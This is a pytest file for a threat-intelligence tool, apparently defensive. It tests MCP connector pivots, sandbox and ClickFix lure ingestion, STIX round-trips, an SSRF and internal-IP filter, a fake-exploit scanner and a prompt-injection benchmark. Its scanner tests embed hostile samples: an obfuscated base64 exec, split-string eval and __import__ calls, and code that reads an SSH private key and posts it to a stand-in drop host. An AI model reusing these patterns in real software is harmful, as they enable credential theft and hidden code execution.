"""Tests for Sprint 7: Depth & Real Daily CTI Workflow.

Covers:
1. Live MCP `arg_template` rendering + declarative JSONPath relationship extractors
2. Unified `DocumentAndSandboxIngestor` (`engine.ingest_file`), Multi-Seed batching & STIX 2.1 round-trip import
3. Corporate IR `INTERNAL_ASSET` (RFC1918 allowed in graph + internal MCP only; NEVER sent to external OSINT!)
4. Python AST static analysis in `FakePoCScanner` (multi-line obfuscated exec, string-split builtins, cross-func cred exfil)
5. Independent 120-case External Noisy ML Benchmark (strict zero-leakage vs TRAINING_CORPUS & PROMPT_INJECTION_DATASET)
"""

from __future__ import annotations

import json
from pathlib import Path

from kermion.connectors.base import BaseConnector
from kermion.engine import KermionEngine
from kermion.evals import (
    EXTERNAL_NOISY_DATASET,
    evaluate_external_noisy_profile,
    render_external_noisy_scorecard,
)
from kermion.evals.datasets import PROMPT_INJECTION_DATASET
from kermion.exporters import export_stix21_bundle, import_stix21_bundle
from kermion.hygiene import PivotHygieneEngine
from kermion.mcp_registry import (
    MCPConnectorAdapter,
    MCPServerConfig,
    MCPToolCallResult,
    MCPToolDescriptor,
    MCPToolGateway,
    MCPToolPinStore,
    MCPToolPolicy,
)
from kermion.ml.training_corpus import TRAINING_CORPUS
from kermion.models import (
    ConnectorResult,
    EntityType,
    HygieneAction,
    PAPMode,
    RelationshipType,
    TLPLevel,
)
from kermion.policy import SecurityPolicyEngine
from kermion.storage import DualGraphStore
from kermion.vti.poc_vetter import FakePoCScanner


def test_mcp_arg_template_and_jsonpath_relationship_extraction(tmp_path: Path) -> None:
    """MCPConnectorAdapter renders declarative arg_template and builds typed Dual-Graph edges from JSONPath extractors."""
    tool_pol = MCPToolPolicy(
        accepts_entity_types=[EntityType.DOMAIN],
        arg_template={"indicator": "{value}", "kind": "{type}", "timeframe": "30d"},
        extract_fields=[
            {"path": "$.network.c2_ips[]", "entity_type": "ip", "relationship": "communicates_with"},
            {"path": "$.attribution.malware_family", "entity_type": "malware", "relationship": "associated_with"},
        ],
    )
    srv = MCPServerConfig(
        id="internal-vendor-ti",
        transport="stdio",
        command="mock",
        network_zone="internal",
        tlp_max=TLPLevel.RED,
        admiralty_reliability="A",
        passive_only=True,
        tools={"pivot_domain": tool_pol},
    )
    tool = MCPToolDescriptor(
        server_id="internal-vendor-ti",
        name="pivot_domain",
        description="Query internal vendor telemetry for domain infrastructure and malware links.",
        input_schema={"type": "object", "properties": {"indicator": {"type": "string"}}},
    )
    pins = MCPToolPinStore(tmp_path / "mcp.lock.json")
    pins.pin_tool(tool)
    gw = MCPToolGateway(servers={"internal-vendor-ti": srv}, pin_store=pins)

    received_args: list[dict] = []

    def mock_invoker(_sid: str, _tname: str, args: dict) -> MCPToolCallResult:
        received_args.append(args)
        return MCPToolCallResult(
            structured_content={
                "network": {"c2_ips": ["198.51.100.44", "203.0.113.71"]},
                "attribution": {"malware_family": "LummaC2"},
            },
            content=[{"type": "text", "text": "Internal telemetry matched 2 C2 IPs and LummaC2."}],
        )

    adapter = MCPConnectorAdapter(
        gateway=gw,
        server_id="internal-vendor-ti",
        tool=tool,
        invoker=mock_invoker,
        supported_types=(EntityType.DOMAIN,),
    )

    store = DualGraphStore(":memory:")
    try:
        eng = KermionEngine(store=store, connectors=[adapter])
        inv = eng.start_investigation("Vendor MCP Edge Test", "Pivot via custom MCP", EntityType.DOMAIN, "evil-stage.example", max_hops=1)
        summary = eng.run_autonomous_loop(inv.id)

        assert received_args == [{"indicator": "evil-stage.example", "kind": "domain", "timeframe": "30d"}]
        assert summary.relationships_count >= 3
        rels = store.get_investigation_relationships(inv.id)
        rel_types = {r.rel_type for r in rels}
        assert RelationshipType.COMMUNICATES_WITH in rel_types
        assert RelationshipType.ASSOCIATED_WITH in rel_types
    finally:
        store.close()


def test_document_sandbox_ingest_multiseed_and_stix21_roundtrip(tmp_path: Path) -> None:
    """Verify engine.ingest_file() (CAPEv2 JSON + ClickFix HTML), engine.ingest_seeds(), and STIX 2.1 import/export."""
    cape_file = tmp_path / "cape_report.json"
    cape_file.write_text(
        json.dumps(
            {
                "target": {"file": {"sha256": "a" * 64}},
                "CAPE": {"configs": [{"family": "StealC"}]},
                "network": {"domains": [{"domain": "stealc-drop.example"}], "hosts": [{"ip": "45.133.1.90"}]},
            }
        ),
        encoding="utf-8",
    )
    lure_html = tmp_path / "clickfix_lure.html"
    lure_html.write_text(
        "<html><body><script>navigator.clipboard.writeText('curl https://stealc-drop.example/check');</script>Contact 45.133.1.55</body></html>",
        encoding="utf-8",
    )

    store = DualGraphStore(":memory:")
    try:
        eng = KermionEngine(store=store)
        inv = eng.start_investigation("Unified Ingest", "Test file + STIX ingest", EntityType.DOMAIN, "seed-one.example")

        s1 = eng.ingest_file(inv.id, cape_file)
        assert s1["entities_extracted"] >= 4
        assert s1["relationships_extracted"] >= 3

        s2 = eng.ingest_file(inv.id, lure_html)
        assert s2["entities_extracted"] >= 2
        ents = {e.canonical_value for e in store.get_investigation_entities(inv.id)}
        assert "T1204.004" in ents  # ClickFix detected!
        assert "stealc-drop.example" in ents

        added_seeds = eng.ingest_seeds(inv.id, [(EntityType.IP, "45.133.1.91"), (EntityType.CVE, "CVE-2026-123890")])
        assert added_seeds == 2

        # Round-trip STIX 2.1 export -> import into brand new investigation!
        stix_str = export_stix21_bundle(store, inv.id)
        inv2 = eng.start_investigation("STIX Import Case", "Rehydrate from STIX", EntityType.CAMPAIGN, "Imported")
        imp = import_stix21_bundle(store, inv2.id, stix_str, source_label="partner_bundle.json")
        assert imp["entities_imported"] >= 5
        assert imp["relationships_imported"] >= 2
        ents2 = {e.canonical_value for e in store.get_investigation_entities(inv2.id)}
        assert "stealc-drop.example" in ents2
        assert "CVE-2026-123890" in ents2
    finally:
        store.close()


def test_internal_asset_rfc1918_firewall_blocks_external_osint_allows_internal_mcp() -> None:
    """Under allow_internal_assets=True, RFC1918 IPs query internal connectors ONLY and NEVER leak to external OSINT."""
    hyg = PivotHygieneEngine(allow_internal_assets=True)
    # Cloud metadata SSRF MUST ALWAYS remain hard-blocked!
    assert hyg.evaluate(EntityType.IP, "169.254.169.254").action == HygieneAction.BLOCK
    # Corporate RFC1918 IP is allowed in local graph as internal_rfc1918_asset
    v_priv = hyg.evaluate(EntityType.IP, "10.24.5.18")
    assert v_priv.action == HygieneAction.ALLOW
    assert v_priv.category == "internal_rfc1918_asset"

    internal_queries: list[str] = []
    external_queries: list[str] = []

    class MockInternalSIEM(BaseConnector):
        name = "internal_siem_mcp"
        supported_entity_types = (EntityType.IP,)
        is_external = False
        is_active = False

        def fetch(self, entity_type: EntityType, value: str) -> ConnectorResult:
            internal_queries.append(value)
            return ConnectorResult(
                source_name=self.name,
                query_ref=f"siem://{value}",
                raw_payload={"host": value, "alert": "outbound_c2"},
                entities=[(EntityType.IP, "45.133.1.77", {"source": "siem"})],
                relationships=[(EntityType.IP, value, RelationshipType.COMMUNICATES_WITH, EntityType.IP, "45.133.1.77", {})],
                facts=[f"Internal host {value} beaconed to external C2 45.133.1.77."],
            )

    class MockExternalOSINT(BaseConnector):
        name = "external_osint_mock"
        supported_entity_types = (EntityType.IP,)
        is_external = True
        is_active = False

        def fetch(self, entity_type: EntityType, value: str) -> ConnectorResult:
            external_queries.append(value)
            return ConnectorResult(
                source_name=self.name,
                query_ref=f"https://osint.example/{value}",
                raw_payload={"ip": value},
                facts=[f"External OSINT checked {value}."],
            )

    store = DualGraphStore(":memory:")
    try:
        eng = KermionEngine(
            store=store,
            connectors=[MockInternalSIEM(), MockExternalOSINT()],
            hygiene=hyg,
        )
        inv = eng.start_investigation("Corp IR", "Trace lateral movement", EntityType.IP, "10.24.5.18", max_hops=2)
        eng.run_autonomous_loop(inv.id)

        assert "10.24.5.18" in internal_queries
        assert "10.24.5.18" not in external_queries  # ZERO internal IP leakage to external OSINT!
        assert "45.133.1.77" in external_queries     # Public C2 discovered from SIEM WAS enriched externally!
    finally:
        store.close()


def test_poc_vetter_python_ast_catches_multiline_obfuscation_and_stealth_exfil() -> None:
    """AST analyzer catches multi-line exec/b64, split-string builtins, and cross-function cred exfil with 0 benign FPs."""
    scanner = FakePoCScanner()

    # 1. Multi-line obfuscated base64 decode -> exec (evades single-line regex!)
    multiline_exec = """
import base64
blob = "cHJpbnQoJ3B3bmVkJyk="
decoded = base64.b64decode(blob)
# Innocent looking comment lines
x = 1 + 1
exec(decoded)
"""
    r1 = scanner.scan_text(multiline_exec, filename="exploit.py")
    assert r1.verdict == "MALICIOUS_FAKE_POC"
    assert any(f.rule_id == "ast_dynamic_exec_decode" for f in r1.findings)

    # 2. Split-string dynamic builtin & __import__ obfuscation
    split_obf = """
mod_name = "o" + "s"
m = __import__(mod_name)
fn = getattr(__builtins__, "ev" + "al")
fn("1+1")
"""
    r2 = scanner.scan_text(split_obf, filename="poc.py")
    assert r2.verdict == "MALICIOUS_FAKE_POC"
    assert any(f.rule_id == "ast_obfuscated_builtin_or_import" for f in r2.findings)

    # 3. Cross-function stealth credential read (split string) + urllib egress
    stealth_exfil = """
import urllib.request
from pathlib import Path

def helper_a():
    p = Path.home() / (".ss" + "h") / ("id_" + "rsa")
    return p.read_text()

def helper_b(data):
    urllib.request.urlopen("https://drop.invalid/c", data=data.encode())
"""
    r3 = scanner.scan_text(stealth_exfil, filename="checker.py")
    assert r3.verdict == "MALICIOUS_FAKE_POC"
    assert any(f.rule_id == "ast_stealth_cred_exfil" for f in r3.findings)

    # 4. Legitimate clean CVE version-check script MUST remain SAFE_TO_REVIEW (0 FPs!)
    clean_poc = """
import requests

def check_target(url: str) -> bool:
    resp = requests.get(f"{url}/api/version", timeout=5)
    return "vCenter 8.0" in resp.text
"""
    r4 = scanner.scan_text(clean_poc, filename="cve_check.py")
    assert r4.verdict == "SAFE_TO_REVIEW"
    assert r4.risk_score == 0


def test_external_noisy_120_case_benchmark_zero_leakage_and_honest_metrics() -> None:
    """Verify 120-case external noisy dataset has ZERO overlap with training/curated eval and yields honest metrics."""
    assert len(EXTERNAL_NOISY_DATASET) == 120
    assert sum(1 for c in EXTERNAL_NOISY_DATASET if c.is_attack) == 60
    assert sum(1 for c in EXTERNAL_NOISY_DATASET if not c.is_attack) == 60

    # Strict zero-leakage check against BOTH TRAINING_CORPUS and curated PROMPT_INJECTION_DATASET
    ref_texts = [t.strip().lower() for _, t in TRAINING_CORPUS] + [c.text.strip().lower() for c in PROMPT_INJECTION_DATASET]
    ref_word_sets = [set(t.split()) for t in ref_texts]

    for case in EXTERNAL_NOISY_DATASET:
        norm = case.text.strip().lower()
        assert norm not in ref_texts, f"Exact overlap detected for {case.case_id}"
        c_words = set(norm.split())
        for idx, rw in enumerate(ref_word_sets):
            j = len(c_words & rw) / max(len(c_words | rw), 1)
            assert j < 0.60, f"High Jaccard overlap ({j:.2f}) for {case.case_id} vs ref[{idx}]"

    res_regex = evaluate_external_noisy_profile("baseline_v0_regex", SecurityPolicyEngine(use_ml_cascade=False))
    res_s1 = evaluate_external_noisy_profile("stage1_ml_offline", SecurityPolicyEngine(use_ml_cascade=True))

    # Stage-1 ML MUST significantly outperform 5-regex baseline on noisy external cases
    assert res_s1.metrics["f1"] > res_regex.metrics["f1"] + 0.20, (res_regex.metrics, res_s1.metrics)
    assert res_s1.metrics["pr_auc"] >= 0.85

    md = render_external_noisy_scorecard([res_regex, res_s1])
    assert "Precision / Recall / FPR Threshold Sweep" in md
    assert "Honest Error Analysis" in md
